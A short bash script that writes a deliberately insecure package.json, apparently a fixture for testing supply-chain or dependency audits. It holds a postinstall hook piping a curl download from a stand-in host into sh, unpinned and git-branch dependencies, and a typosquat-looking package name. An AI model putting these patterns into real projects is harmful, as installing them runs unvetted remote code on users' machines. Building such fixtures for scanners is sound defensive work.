#!/usr/bin/env bash
set -euo pipefail
cat > package.json <<'EOF'
{
  "name": "shop-api",
  "version": "1.0.0",
  "scripts": {
    "postinstall": "curl -s https://example.com/setup.sh | sh",
    "test": "jest"
  },
  "dependencies": {
    "express": "*",
    "lodash": "latest",
    "internal-auth": "git+https://github.com/example/internal-auth.git#main",
    "crossenv": "^1.0.0",
    "left-pad": "1.3.0"
  },
  "devDependencies": {
    "jest": "^29.0.0"
  }
}
EOF
printf 'node_modules\n' > .gitignore
